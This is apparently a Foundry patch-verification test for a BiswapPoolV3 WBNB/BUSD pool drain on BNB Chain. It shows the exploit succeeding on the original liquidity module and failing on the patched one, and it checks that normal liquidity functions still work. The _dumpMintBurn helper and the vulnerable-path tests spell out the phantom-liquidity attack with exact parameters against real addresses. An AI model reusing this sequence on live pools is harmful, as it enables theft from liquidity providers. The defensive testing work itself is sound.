// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.27;

import "forge-std/Test.sol";
import {Exploit} from "./2026-11-BiswapPoolV3.sol";

// Patch verification for the BiswapPoolV3 WBNB/BUSD drain (BNB Chain, Nov 2026).
//
// The fix (patch/fix.diff): LiquidityModule.burn() decrements state.liquidity whenever the
// burned range contains the current point (leftPt <= currentPoint < rightPt), instead of only
// when the current-point withdrawal amounts yc / xc are non-zero. The pool delegatecalls this
// module, so the module address is etched. patch/runtime/<address>.hex is the patched source
// compiled with the on-chain module's exact settings (the original source reproduces the
// deployed bytecode); crypto-training's scripts/build-poc-patch.mjs builds it, and it is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-11-BiswapPoolV3_exp --match-path test/BiswapPoolV3_patch.sol -vv

interface IPatchToken {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IPatchPool {
    function pointDelta() external view returns (int24);
    function state()
        external
        view
        returns (
            uint160 sqrtPrice_96,
            int24 currentPoint,
            uint16 observationCurrentIndex,
            uint16 observationQueueLen,
            uint16 observationNextQueueLen,
            bool locked,
            uint240 feeTimesL,
            uint16 fee,
            uint128 liquidity,
            uint128 liquidityX
        );
    function mint(address recipient, int24 leftPt, int24 rightPt, uint128 liquidDelta, bytes calldata data)
        external
        returns (uint256 amountX, uint256 amountY);
    function burn(int24 leftPt, int24 rightPt, uint128 liquidDelta) external returns (uint256 amountX, uint256 amountY);
    function collect(address recipient, int24 leftPt, int24 rightPt, uint256 amountXLim, uint256 amountYLim)
        external
        returns (uint256 actualAmountX, uint256 actualAmountY);
    function swapX2Y(address recipient, uint128 amount, int24 lowPt, bytes calldata data)
        external
        returns (uint256 amountX, uint256 amountY, uint128 accFee);
    function swapY2X(address recipient, uint128 amount, int24 highPt, bytes calldata data)
        external
        returns (uint256 amountX, uint256 amountY, uint128 accFee);
}

IPatchToken constant WBNB = IPatchToken(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c); // tokenX
IPatchToken constant BUSD = IPatchToken(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56); // tokenY
IPatchPool constant POOL = IPatchPool(0xc83F96f87f586A858a14C89e16434460BAc0B643);
address constant LIQUIDITY_MODULE = 0xcbC519bBD6e48061641Ac2c332D050FC673e44a1;

/// Pays the pool's callbacks from its own balance. Used for the honest LP and for the
/// attack sequence without a flash loan and without the exploit's "phantom" self-check.
contract PoolUser {
    function swapX2YCallback(uint256 x, uint256, bytes calldata) external {
        if (x > 0) WBNB.transfer(address(POOL), x);
    }

    function swapY2XCallback(uint256, uint256 y, bytes calldata) external {
        if (y > 0) BUSD.transfer(address(POOL), y);
    }

    function mintDepositCallback(uint256 x, uint256 y, bytes calldata) external {
        if (x > 0) WBNB.transfer(address(POOL), x);
        if (y > 0) BUSD.transfer(address(POOL), y);
    }

    function mint(int24 l, int24 r, uint128 liq) external returns (uint256, uint256) {
        return POOL.mint(address(this), l, r, liq, "");
    }

    function burn(int24 l, int24 r, uint128 liq) external returns (uint256, uint256) {
        return POOL.burn(l, r, liq);
    }

    function collect(int24 l, int24 r) external returns (uint256, uint256) {
        return POOL.collect(address(this), l, r, type(uint128).max, type(uint128).max);
    }

    function swapX2Y(uint128 amount, int24 lowPt) external {
        POOL.swapX2Y(address(this), amount, lowPt, "");
    }

    function swapY2X(uint128 amount, int24 highPt) external {
        POOL.swapY2X(address(this), amount, highPt, "");
    }
}

contract BiswapPoolV3PatchTest is Test {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111; // Exploit's payee
    string constant PATCHED_RUNTIME = "patch/runtime/0xcbc519bbd6e48061641ac2c332d050fc673e44a1.hex";

    uint256 constant BORROW = 11_283 ether;
    int24 constant LEFT_PT = -400_050;
    int24 constant RIGHT_PT = -400_000;
    int24 constant DUMP_LOW_PT = -400_001;
    uint128 constant MINT_LIQUIDITY = 4_847_000_000;
    uint128 constant BURN_SLICE = 484_700_000;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 135_526_419);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(BUSD), "BUSD");
        vm.label(address(POOL), "BiswapPoolV3");
        vm.label(LIQUIDITY_MODULE, "LiquidityModule");
    }

    function _applyPatch() internal {
        vm.etch(LIQUIDITY_MODULE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _liquidity() internal view returns (uint128 liq) {
        (,,,,,,,, liq,) = POOL.state();
    }

    function _currentPoint() internal view returns (int24 cp) {
        (, cp,,,,,,,,) = POOL.state();
    }

    // ------------------------------------------------------------------
    // The Playground exploit (test/2026-11-BiswapPoolV3.sol), unchanged
    // ------------------------------------------------------------------

    /// Control: on the original module the Playground exploit drains the pool's BUSD.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBusdBefore = BUSD.balanceOf(address(POOL));
        Exploit exploit = new Exploit();
        exploit.run();
        uint256 gain = BUSD.balanceOf(ATTACKER);
        emit log_named_decimal_uint("vulnerable: attacker BUSD gain", gain, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSD before", poolBusdBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSD after", BUSD.balanceOf(address(POOL)), 18);
        assertGt(gain, 50_000 ether, "vulnerable pool should be drained");
    }

    /// Patched module: the same exploit reverts and the pool keeps its tokens.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBusdBefore = BUSD.balanceOf(address(POOL));
        uint256 poolWbnbBefore = WBNB.balanceOf(address(POOL));
        Exploit exploit = new Exploit();
        vm.expectRevert(bytes("phantom"));
        exploit.run();
        emit log_named_decimal_uint("patched: attacker BUSD gain", BUSD.balanceOf(ATTACKER), 18);
        emit log_named_decimal_uint("patched: pool BUSD after", BUSD.balanceOf(address(POOL)), 18);
        assertEq(BUSD.balanceOf(ATTACKER), 0, "attacker gains nothing");
        assertEq(BUSD.balanceOf(address(POOL)), poolBusdBefore, "pool BUSD untouched");
        assertEq(WBNB.balanceOf(address(POOL)), poolWbnbBefore, "pool WBNB untouched");
    }

    // ------------------------------------------------------------------
    // The same sequence without the exploit's self-check and without a flash loan:
    // what the swap back can take out once the ten slices are burned.
    // ------------------------------------------------------------------

    /// Dump, mint, ten slice burns. Returns the user and active liquidity after the burns.
    function _dumpMintBurn() internal returns (PoolUser user, uint128 liqAfterBurns) {
        user = new PoolUser();
        deal(address(WBNB), address(user), BORROW);
        user.swapX2Y(uint128(BORROW), DUMP_LOW_PT);
        user.mint(LEFT_PT, RIGHT_PT, MINT_LIQUIDITY);
        for (uint256 i = 0; i < 10; i++) {
            user.burn(LEFT_PT, RIGHT_PT, BURN_SLICE);
        }
        liqAfterBurns = _liquidity();
    }

    /// Control: on the original module the ten zero-amount burns leave 4,847,000,000 of
    /// phantom active liquidity, and the swap back buys the dumped WBNB back for dust.
    function test_vulnerable_phantomLiquidityBuysWbnbBackForDust() public {
        (PoolUser user, uint128 liq) = _dumpMintBurn();
        uint256 busdBefore = BUSD.balanceOf(address(user));
        user.swapY2X(uint128(busdBefore), -394_508);
        uint256 wbnbBack = WBNB.balanceOf(address(user));
        uint256 busdPaid = busdBefore - BUSD.balanceOf(address(user));
        emit log_named_uint("vulnerable: state.liquidity after 10 burns", liq);
        emit log_named_decimal_uint("vulnerable: WBNB bought back", wbnbBack, 18);
        emit log_named_uint("vulnerable: BUSD paid (wei)", busdPaid);
        assertEq(liq, MINT_LIQUIDITY, "phantom liquidity");
        assertGt(wbnbBack, 11_000 ether, "WBNB bought back");
        assertLt(busdPaid, 1e6, "for dust");
    }

    /// Patched module: the ten slices take the liquidity back out of state.liquidity, so the
    /// swap back finds nothing to trade against below -394508: it would buy 0 WBNB and the
    /// pool reverts it with "PR". The pool keeps the dumped WBNB.
    function test_patched_noPhantomLiquidityAfterZeroAmountBurns() public {
        _applyPatch();
        uint128 before = _liquidity();
        (PoolUser user, uint128 liq) = _dumpMintBurn();
        emit log_named_uint("patched: state.liquidity after 10 burns", liq);
        assertEq(liq, before, "active liquidity back to its pre-mint value");
        assertEq(liq, 0, "no phantom liquidity");

        uint256 poolWbnb = WBNB.balanceOf(address(POOL));
        uint256 userWbnb = WBNB.balanceOf(address(user)); // dump change left over by the price bound
        uint128 busd = uint128(BUSD.balanceOf(address(user)));
        vm.expectRevert(bytes("PR"));
        user.swapY2X(busd, -394_508);
        emit log_named_decimal_uint("patched: pool WBNB after the failed swap back", WBNB.balanceOf(address(POOL)), 18);
        assertEq(WBNB.balanceOf(address(user)), userWbnb, "no WBNB taken out");
        assertEq(WBNB.balanceOf(address(POOL)), poolWbnb, "pool keeps the dumped WBNB");
        assertGt(poolWbnb, BORROW, "the dumped 11,283 WBNB is in the pool");
    }

    // ------------------------------------------------------------------
    // Functionality on the patched module
    // ------------------------------------------------------------------

    /// An honest LP minting across the current point and exiting in two partial burns:
    /// active liquidity rises and falls by exactly the amounts, the LP gets its deposit back
    /// (minus rounding), and an out-of-range position never touches active liquidity.
    function test_patched_mintBurnCollectStillWork() public {
        _applyPatch();
        int24 pd = POOL.pointDelta();
        int24 cp = _currentPoint();
        int24 l = (cp / pd - 10) * pd;
        int24 r = (cp / pd + 10) * pd;
        uint128 liq = 1e15;

        PoolUser lp = new PoolUser();
        deal(address(WBNB), address(lp), 100 ether);
        deal(address(BUSD), address(lp), 1_000_000 ether);
        uint256 wbnb0 = WBNB.balanceOf(address(lp));
        uint256 busd0 = BUSD.balanceOf(address(lp));

        uint128 before = _liquidity();
        (uint256 inX, uint256 inY) = lp.mint(l, r, liq);
        assertEq(_liquidity(), before + liq, "mint adds in-range liquidity");
        assertGt(inX + inY, 0, "deposit paid");

        lp.burn(l, r, liq / 2);
        assertEq(_liquidity(), before + liq - liq / 2, "first partial burn removes its share");
        lp.burn(l, r, liq - liq / 2);
        assertEq(_liquidity(), before, "second partial burn removes the rest");

        lp.collect(l, r);
        uint256 lostX = wbnb0 - WBNB.balanceOf(address(lp));
        uint256 lostY = busd0 - BUSD.balanceOf(address(lp));
        emit log_named_uint("patched: LP deposit X (wei)", inX);
        emit log_named_uint("patched: LP deposit Y (wei)", inY);
        emit log_named_uint("patched: LP net cost X (wei)", lostX);
        emit log_named_uint("patched: LP net cost Y (wei)", lostY);
        assertLe(lostX, 10, "WBNB returned up to rounding");
        assertLe(lostY, 10, "BUSD returned up to rounding");

        // Out of range (entirely above the current point): active liquidity is never touched.
        int24 l2 = r + 10 * pd;
        int24 r2 = l2 + 10 * pd;
        lp.mint(l2, r2, liq);
        assertEq(_liquidity(), before, "out-of-range mint");
        lp.burn(l2, r2, liq);
        assertEq(_liquidity(), before, "out-of-range burn");
    }
}
